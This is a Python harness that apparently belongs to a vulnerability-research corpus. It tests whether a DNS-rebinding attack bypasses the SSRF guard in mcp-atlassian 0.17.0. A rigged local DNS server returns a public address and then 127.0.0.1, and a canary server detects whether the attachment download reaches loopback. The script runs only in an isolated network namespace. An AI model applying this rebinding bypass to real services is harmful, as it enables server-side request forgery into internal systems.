#!/usr/bin/env python3
"""Real DNS-rebinding proof for the mcp-atlassian 0.17.0 patch residual.

The patch-differential judge called the 0.17.0 fix vulnerable because
`validate_url_for_ssrf` resolves the hostname once at validation and the HTTP
client resolves it again when connecting (B14). This harness tests that claim
with a real local DNS server instead of a stub:

* it runs in a fresh network + mount namespace as root (see the command below),
  brings up loopback, and bind-mounts a private /etc/resolv.conf onto
  127.0.0.1;
* the DNS server answers A queries for `rebind.ssrefuse.test` with a public
  address first and 127.0.0.1 second, and always answers `blocked.ssrefuse.test`
  with 127.0.0.1;
* a canary HTTP server on 127.0.0.1 logs the requests.

The parent starts the servers and runs two children against the fixed source:
one calls the real `validate_url_for_ssrf` and then `download_attachment`, the
other passes a host that resolves directly to loopback so the guard blocks it.
A third child runs the vulnerable 0.16.1 source as a control.

Run from a WSL Kali shell as root:

    sudo unshare -nm /tmp/cve-venv/bin/python \
      corpus/realworld/cve2026/b14_rebind_proof.py

`/tmp/cve-venv` is the venv that has mcp-atlassian's dependencies (created for
dynamic_bench.py). The sources are expected in corpus/realworld/_src.
"""
from __future__ import annotations

import argparse
import json
import os
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

REPO = Path(__file__).resolve().parents[3]
SRC = REPO / "corpus" / "realworld" / "_src"
FIXED = SRC / "mcp-atlassian-0.17.0"
VULN = SRC / "mcp-atlassian-0.16.1"
OUT = Path(__file__).resolve().parent / "rebind-results.json"

DNS_PORT = 53
CANARY_PORT = 18081
PUBLIC_IP = "93.184.216.34"
REBIND_HOST = "rebind.ssrefuse.test"
BLOCKED_HOST = "blocked.ssrefuse.test"
LOOPBACK_HOST = "loopback.ssrefuse.test"


class DnsState:
    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.counts: dict[str, int] = {}
        self.queries: list[dict] = []

    def answer_for(self, host: str) -> str | None:
        with self.lock:
            n = self.counts.get(host, 0) + 1
            self.counts[host] = n
            if host == REBIND_HOST:
                ip = PUBLIC_IP if n == 1 else "127.0.0.1"
            elif host in (BLOCKED_HOST, LOOPBACK_HOST):
                ip = "127.0.0.1"
            else:
                ip = None
            self.queries.append({"host": host, "n": n, "answer": ip,
                                 "qtype": 1})
            return ip


def _parse_question(data: bytes) -> tuple[str, int, int, int] | None:
    if len(data) < 12:
        return None
    qdcount = struct.unpack("!H", data[4:6])[0]
    if qdcount != 1:
        return None
    i = 12
    labels = []
    while i < len(data) and data[i] != 0:
        length = data[i]
        i += 1
        labels.append(data[i:i + length].decode("ascii", "replace"))
        i += length
    if i >= len(data):
        return None
    i += 1
    if i + 4 > len(data):
        return None
    qtype, qclass = struct.unpack("!HH", data[i:i + 4])
    return ".".join(labels), qtype, qclass, i + 4


def _dns_response(data: bytes, state: DnsState) -> bytes | None:
    parsed = _parse_question(data)
    if parsed is None:
        return None
    host, qtype, qclass, qend = parsed
    question = data[12:qend]
    answers = b""
    ancount = 0
    if qtype == 1 and qclass == 1:
        ip = state.answer_for(host)
        if ip is not None:
            answers = (
                b"\xc0\x0c"
                + struct.pack("!HHIH", 1, 1, 0, 4)
                + socket.inet_aton(ip)
            )
            ancount = 1
    else:
        with state.lock:
            state.queries.append({"host": host, "n": 0, "answer": None,
                                  "qtype": qtype})
    header = struct.pack("!HHHHHH", struct.unpack("!H", data[:2])[0],
                         0x8180, 1, ancount, 0, 0)
    return header + question + answers


def start_dns(state: DnsState) -> threading.Thread:
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("127.0.0.1", DNS_PORT))

    def serve() -> None:
        while True:
            try:
                data, addr = sock.recvfrom(4096)
            except OSError:
                return
            reply = _dns_response(data, state)
            if reply:
                sock.sendto(reply, addr)

    thread = threading.Thread(target=serve, daemon=True)
    thread.start()
    return thread


class CanaryState:
    def __init__(self) -> None:
        self.lock = threading.Lock()
        self.hits: list[dict] = []

    def add(self, entry: dict) -> None:
        with self.lock:
            self.hits.append(entry)


class Canary(BaseHTTPRequestHandler):
    state: CanaryState

    def do_GET(self):  # noqa: N802
        self.state.add({"method": "GET", "path": self.path,
                        "ts": time.time()})
        if self.path in ("/rebind-proof", "/vuln-proof"):
            body = b"SSREFUSE-B14-REBIND\n"
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, *_args):
        pass


def start_canary(state: CanaryState) -> ThreadingHTTPServer:
    handler = type("BoundCanary", (Canary,), {"state": state})
    server = ThreadingHTTPServer(("127.0.0.1", CANARY_PORT), handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def _child_fixed_rebind() -> dict:
    from mcp_atlassian.confluence.attachments import AttachmentsMixin
    from mcp_atlassian.confluence.config import ConfluenceConfig
    from mcp_atlassian.utils.urls import validate_url_for_ssrf

    url = f"http://{REBIND_HOST}:{CANARY_PORT}/rebind-proof"
    error = validate_url_for_ssrf(url)
    result = {"validation_error": error, "fetched": False}
    if error is not None:
        return result
    config = ConfluenceConfig(
        url=f"http://{REBIND_HOST}:{CANARY_PORT}",
        auth_type="pat",
        personal_token="dummy-token",
        ssl_verify=False,
    )
    client = AttachmentsMixin(config=config)
    target = Path.cwd() / "b14-rebind-download.bin"
    target.unlink(missing_ok=True)
    result["fetched"] = True
    result["returned"] = client.download_attachment(url, str(target))
    result["file_written"] = target.exists()
    result["file_body"] = (target.read_text(encoding="utf-8", errors="replace")
                           if target.exists() else None)
    return result


def _child_fixed_blocked() -> dict:
    from mcp_atlassian.utils.urls import validate_url_for_ssrf

    url = f"http://{BLOCKED_HOST}:{CANARY_PORT}/blocked-proof"
    return {"validation_error": validate_url_for_ssrf(url), "fetched": False}


def _child_vuln_fetch() -> dict:
    from mcp_atlassian.confluence.attachments import AttachmentsMixin
    from mcp_atlassian.confluence.config import ConfluenceConfig

    url = f"http://{LOOPBACK_HOST}:{CANARY_PORT}/vuln-proof"
    config = ConfluenceConfig(
        url=f"http://{LOOPBACK_HOST}:{CANARY_PORT}",
        auth_type="pat",
        personal_token="dummy-token",
        ssl_verify=False,
    )
    client = AttachmentsMixin(config=config)
    target = Path("/tmp/b14-vuln-download.bin")
    target.unlink(missing_ok=True)
    returned = client.download_attachment(url, str(target))
    return {
        "validation_error": None,
        "fetched": True,
        "returned": returned,
        "file_written": target.exists(),
        "file_body": (target.read_text(encoding="utf-8", errors="replace")
                      if target.exists() else None),
    }


CHILDREN = {
    "fixed_rebind": (_child_fixed_rebind, FIXED),
    "fixed_blocked": (_child_fixed_blocked, FIXED),
    "vuln_fetch": (_child_vuln_fetch, VULN),
}


def run_child(name: str, out_path: Path) -> dict:
    func, source = CHILDREN[name]
    sys.path.insert(0, str(source))
    import mcp_atlassian

    result = func()
    result["module_file"] = mcp_atlassian.__file__
    result["source_exists"] = source.exists()
    out_path.write_text(json.dumps(result, indent=2), encoding="utf-8")
    return result


def setup_netns() -> tuple[Path, Path]:
    """Bring up loopback and bind-mount a private resolv.conf over /etc."""
    subprocess.run(["ip", "link", "set", "lo", "up"], check=True)
    tmp = Path(tempfile.mkdtemp(prefix="b14-dns-"))
    resolv = tmp / "resolv.conf"
    resolv.write_text(
        "nameserver 127.0.0.1\noptions timeout:1 attempts:1\n",
        encoding="utf-8",
    )
    subprocess.run(["mount", "--bind", str(resolv), "/etc/resolv.conf"],
                   check=True)
    return tmp, resolv


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--child", choices=sorted(CHILDREN))
    parser.add_argument("--out")
    parser.add_argument("--setup", action="store_true",
                        help="bring up loopback and bind resolv.conf (root)")
    args = parser.parse_args()

    if args.child:
        run_child(args.child, Path(args.out))
        return 0

    if not args.setup:
        parser.error("run with --setup as root, e.g. sudo unshare -nm ... --setup")

    tmp_dir, _resolv = setup_netns()
    dns_state = DnsState()
    canary_state = CanaryState()
    start_dns(dns_state)
    canary = start_canary(canary_state)
    children: dict[str, dict] = {}
    try:
        for name in ("fixed_rebind", "fixed_blocked", "vuln_fetch"):
            out_path = tmp_dir / f"{name}.json"
            env = dict(os.environ)
            python = sys.executable
            proc = subprocess.run(
                [python, str(Path(__file__).resolve()),
                 "--child", name, "--out", str(out_path)],
                env=env, cwd=str(tmp_dir), capture_output=True, text=True,
                timeout=120,
            )
            if out_path.exists():
                children[name] = json.loads(out_path.read_text(encoding="utf-8"))
                children[name]["child_returncode"] = proc.returncode
            else:
                children[name] = {
                    "child_failed": True,
                    "returncode": proc.returncode,
                    "stderr": proc.stderr[-1500:],
                }
    finally:
        canary.shutdown()
        subprocess.run(["umount", "/etc/resolv.conf"], check=False)

    dns_queries = dns_state.queries
    canary_hits = canary_state.hits
    hits_by_path = {hit["path"] for hit in canary_hits}
    rebind_dns = [q for q in dns_queries
                  if q["host"] == REBIND_HOST and q.get("qtype") == 1]
    blocked_dns = [q for q in dns_queries
                   if q["host"] == BLOCKED_HOST and q.get("qtype") == 1]
    fixed = children["fixed_rebind"]
    blocked = children["fixed_blocked"]
    result = {
        "harness": (
            "real local DNS in a root network namespace; fixed 0.17.0 "
            "validate_url_for_ssrf followed by the real attachment fetch"
        ),
        "resolver": "/etc/resolv.conf bind-mounted to 127.0.0.1 inside the namespace",
        "dns_queries": dns_queries,
        "canary": canary_hits,
        "children": children,
        "conclusion": {
            "rebind_validation_passed": fixed.get("validation_error") is None,
            "rebind_fetch_hit_canary": "/rebind-proof" in hits_by_path,
            "rebind_first_answer_public": bool(
                rebind_dns and rebind_dns[0].get("answer") == PUBLIC_IP),
            "rebind_second_answer_loopback": bool(
                len(rebind_dns) > 1
                and rebind_dns[1].get("answer") == "127.0.0.1"),
            "blocked_validation_rejected": (
                blocked.get("validation_error") is not None),
            "blocked_fetch_hit_canary": "/blocked-proof" in hits_by_path,
            "vuln_fetch_hit_canary": "/vuln-proof" in hits_by_path,
            "blocked_dns_all_loopback": bool(blocked_dns) and all(
                q.get("answer") == "127.0.0.1" for q in blocked_dns),
        },
    }
    OUT.write_text(json.dumps(result, indent=2), encoding="utf-8")
    print(json.dumps(result["conclusion"], indent=2))
    print(f"wrote {OUT}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
